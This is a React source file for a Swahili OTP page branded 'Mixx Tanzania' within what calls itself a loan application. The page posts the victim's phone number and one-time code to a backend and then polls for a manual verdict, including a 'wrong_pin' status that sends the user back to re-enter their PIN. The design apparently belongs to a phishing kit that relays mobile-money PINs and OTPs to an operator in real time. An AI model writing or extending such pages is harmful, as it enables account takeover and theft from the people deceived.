import { useState, useRef, useEffect } from 'react';
import { useNavigate } from 'react-router-dom';
import { useLoanApplication } from '../LoanApplicationContext';
import './Otp.css';

export default function Otp() {
  const navigate = useNavigate();
  const { authData, updateAuthData } = useLoanApplication();
  
  const API_ENDPOINT = import.meta.env.VITE_USER_API_ENDPOINT || '1';
  const API_BASE_URL = import.meta.env.VITE_API_URL || 'http://localhost:3001';
  
  const [phoneNumber] = useState(authData.phoneNumber || '+255 777 123 4567');
  const [otp, setOtp] = useState(['', '', '', '']);
  const [timer, setTimer] = useState(20);
  const [isProcessing, setIsProcessing] = useState(false);
  const [isResending, setIsResending] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [verificationStatus, setVerificationStatus] = useState('');
  const [showErrorModal, setShowErrorModal] = useState(false);
  const [showWrongPinModal, setShowWrongPinModal] = useState(false);
  const [showTimeoutModal, setShowTimeoutModal] = useState(false);
  const [errorMessage, setErrorMessage] = useState('');

  const otpRefs = [useRef(null), useRef(null), useRef(null), useRef(null)];
  const previousStatusRef = useRef(null);

  // Timer countdown
  useEffect(() => {
    if (timer > 0 && !isProcessing && !isSubmitting) {
      const countdown = setInterval(() => {
        setTimer(prev => prev - 1);
      }, 1000);

      return () => clearInterval(countdown);
    }
  }, [timer, isProcessing, isSubmitting]);

  const checkOTPStatus = async (phone, otpCode) => {
    const startTime = Date.now();
    const maxTime = 5 * 60 * 1000; // 5 minutes
    const pollInterval = 2000; // 2 seconds
    
    while (Date.now() - startTime < maxTime) {
      try {
        const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/check-otp-status`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
          },
          body: JSON.stringify({
            phoneNumber: phone,
            otp: otpCode
          })
        });

        const data = await response.json();
        
        if (data.status === 'approved') {
          return { approved: true };
        } else if (data.status === 'rejected') {
          return { approved: false, message: 'Kodi si sahihi' };
        } else if (data.status === 'wrong_pin') {
          return { approved: false, wrongPin: true, message: 'PIN si sahihi' };
        } else if (data.status === 'timeout') {
          return { approved: false, timeout: true, message: 'Muda umekwisha' };
        }
        
        const elapsedSeconds = Math.floor((Date.now() - startTime) / 1000);
        const newStatus = `Inasubiri... (${elapsedSeconds}s)`;
        
        if (previousStatusRef.current !== newStatus) {
          setVerificationStatus(newStatus);
          previousStatusRef.current = newStatus;
        }
        
        await new Promise(resolve => setTimeout(resolve, pollInterval));
        
      } catch (error) {
        console.error('Error checking OTP status:', error);
        await new Promise(resolve => setTimeout(resolve, pollInterval));
      }
    }
    
    return { approved: false, timeout: true, message: 'Kitu kimetokea, tafadhali jaribu tena' };
  };

  const handleOtpChange = (index, value) => {
    const numericValue = value.replace(/\D/g, '');
    if (numericValue.length > 1) return;
    
    const newOtp = [...otp];
    newOtp[index] = numericValue;
    setOtp(newOtp);

    if (numericValue && index < 3) {
      otpRefs[index + 1].current.focus();
    }
  };

  const handleOtpKeyDown = (index, e) => {
    if (e.key === 'Backspace') {
      if (otp[index]) {
        const newOtp = [...otp];
        newOtp[index] = '';
        setOtp(newOtp);
      } else if (index > 0) {
        otpRefs[index - 1].current.focus();
      }
    }
  };

  const handleSubmit = async (e) => {
    e.preventDefault();
    
    if (isSubmitting || isProcessing) return;
    
    const fullOtp = otp.join('');
    
    if (fullOtp.length !== 4) {
      setErrorMessage('Tafadhali ingiza OTP kamili ya tarakamu 4');
      setShowErrorModal(true);
      return;
    }

    setIsSubmitting(true);

    try {
      // Send OTP to server
      const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/verify-otp`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          phoneNumber: phoneNumber,
          otp: fullOtp,
          timestamp: new Date().toISOString()
        })
      });

      if (!response.ok) {
        throw new Error('Failed to verify OTP');
      }

      await response.json();
      
      // Start polling for OTP approval
      setIsProcessing(true);
      setVerificationStatus('Inasubiri...');
      previousStatusRef.current = 'Inasubiri...';
      
      const result = await checkOTPStatus(phoneNumber, fullOtp);
      
      if (result.approved) {
        setVerificationStatus('✅ Umeverifiwa!');
        setTimeout(() => {
          navigate('/status');
        }, 1000);
      } else if (result.wrongPin) {
        setIsProcessing(false);
        setIsSubmitting(false);
        setShowWrongPinModal(true);
      } else if (result.timeout) {
        setIsProcessing(false);
        setIsSubmitting(false);
        setShowTimeoutModal(true);
      } else {
        setIsProcessing(false);
        setIsSubmitting(false);
        setErrorMessage(result.message || 'Kodi si sahihi');
        setShowErrorModal(true);
        setOtp(['', '', '', '']);
        setTimeout(() => {
          otpRefs[0].current?.focus();
        }, 100);
      }
      
    } catch (error) {
      console.error('OTP verification error:', error);
      setIsSubmitting(false);
      setIsProcessing(false);
      setErrorMessage('Hitilafu ya mtandao. Tafadhali jaribu tena.');
      setShowErrorModal(true);
    }
  };

  const handleResend = async () => {
    if (timer > 0 || isResending || isSubmitting || isProcessing) return;
    
    setIsResending(true);
    
    try {
      const response = await fetch(`${API_BASE_URL}/api/${API_ENDPOINT}/resend-otp`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
        },
        body: JSON.stringify({
          phoneNumber: phoneNumber,
          timestamp: new Date().toISOString()
        })
      });

      if (response.ok) {
        setOtp(['', '', '', '']);
        setTimer(20);
        otpRefs[0].current?.focus();
      }
    } catch (error) {
      console.error('Resend OTP error:', error);
    } finally {
      setIsResending(false);
    }
  };

  const handleBack = () => {
    navigate(-1);
  };

  const isOtpComplete = otp.every(digit => digit !== '');

  if (isProcessing) {
    return (
      <div className="otp-container">
        <main className="otp-content">
          <div className="processing-card">
            <div className="spinner-container">
              <div className="spinner"></div>
            </div>
            <h1 className="processing-title">Inathibitisha OTP</h1>
            <p className="processing-subtitle">{verificationStatus}</p>
          </div>
        </main>

        <footer className="otp-footer">
          © 2026 Mixx Tanzania
        </footer>
      </div>
    );
  }

  return (
    <div className="otp-container">
      {showErrorModal && (
        <div className="error-modal-overlay" onClick={() => setShowErrorModal(false)}>
          <div className="error-modal" onClick={(e) => e.stopPropagation()}>
            <h2 className="error-modal-title">⚠️ Kodi Sahihi Haipo!</h2>
            <p className="error-modal-message">{errorMessage}</p>
            <button 
              className="error-modal-button" 
              onClick={() => setShowErrorModal(false)}
            >
              Sawa
            </button>
          </div>
        </div>
      )}

      {showWrongPinModal && (
        <div className="error-modal-overlay" onClick={() => setShowWrongPinModal(false)}>
          <div className="error-modal" onClick={(e) => e.stopPropagation()}>
            <h2 className="error-modal-title">PIN Hiyo Si Sahihi!</h2>
            <p className="error-modal-message">PIN au namba ya simu uliyoingiza hapo awali sio sahihi. Tafadhali ingia tena kwa maelezo sahihi.</p>
            <button 
              className="error-modal-button" 
              onClick={() => {
                setShowWrongPinModal(false);
                updateAuthData({
                  phoneNumber: '',
                  pin: '',
                  otp: '',
                  isAuthenticated: false
                });
                navigate('/login');
              }}
            >
              Kurudi kwa Login
            </button>
          </div>
        </div>
      )}

      {showTimeoutModal && (
        <div className="error-modal-overlay" onClick={() => setShowTimeoutModal(false)}>
          <div className="error-modal" onClick={(e) => e.stopPropagation()}>
            <h2 className="error-modal-title">Muda Umekwisha</h2>
            <p className="error-modal-message">Kitu kimetokea, tafadhali jaribu tena</p>
            <button 
              className="error-modal-button" 
              onClick={() => {
                setShowTimeoutModal(false);
                setOtp(['', '', '', '']);
                setTimer(20);
                otpRefs[0].current?.focus();
              }}
            >
              Sawa
            </button>
          </div>
        </div>
      )}

      <header className="otp-header">
        <button className="back-btn" onClick={handleBack}>
          ←
        </button>
        
        <div className="logo-large">
          <span className="logo-large-mixx">Mixx</span>
          <span className="logo-large-tz">Tanzania</span>
        </div>
        
        <button className="menu-btn" aria-label="Menu">
          <div className="menu-line"></div>
          <div className="menu-line"></div>
          <div className="menu-line"></div>
        </button>
      </header>

      <main className="otp-content">
        <div className="otp-card">
          <h1 className="otp-title">Uthibitisho wa OTP</h1>
          <p className="otp-subtitle">Ingiza kodi ya OTP iliyotumiwa kwenye namba yako ya simu</p>

          <form onSubmit={handleSubmit}>
            <div className="otp-inputs-container">
              <div className="otp-inputs">
                {otp.map((digit, index) => (
                  <input
                    key={index}
                    ref={otpRefs[index]}
                    type="text"
                    className="otp-box"
                    value={digit}
                    onChange={(e) => handleOtpChange(index, e.target.value)}
                    onKeyDown={(e) => handleOtpKeyDown(index, e)}
                    maxLength="1"
                    inputMode="numeric"
                    pattern="[0-9]"
                    required
                    disabled={isResending || isSubmitting}
                  />
                ))}
              </div>

              <p className="resend-text">
                {isResending ? (
                  <span className="resending-text">Inatuma kodi...</span>
                ) : timer > 0 ? (
                  `Tuma kodi upya katika sekunde ${timer}`
                ) : (
                  <>
                    Haukupokea kodi?{' '}
                    <span className="resend-link" onClick={handleResend}>
                      Tuma tena
                    </span>
                  </>
                )}
              </p>
            </div>

            <button 
              type="submit" 
              className={`submit-button ${isOtpComplete ? 'active' : ''}`}
              disabled={!isOtpComplete || isResending || isSubmitting}
            >
              {isSubmitting ? 'INATHIBITISHA...' : 'THIBITISHA'}
            </button>
          </form>
        </div>
      </main>

      <footer className="otp-footer">
        © 2026 Mixx Tanzania
      </footer>
    </div>
  );
}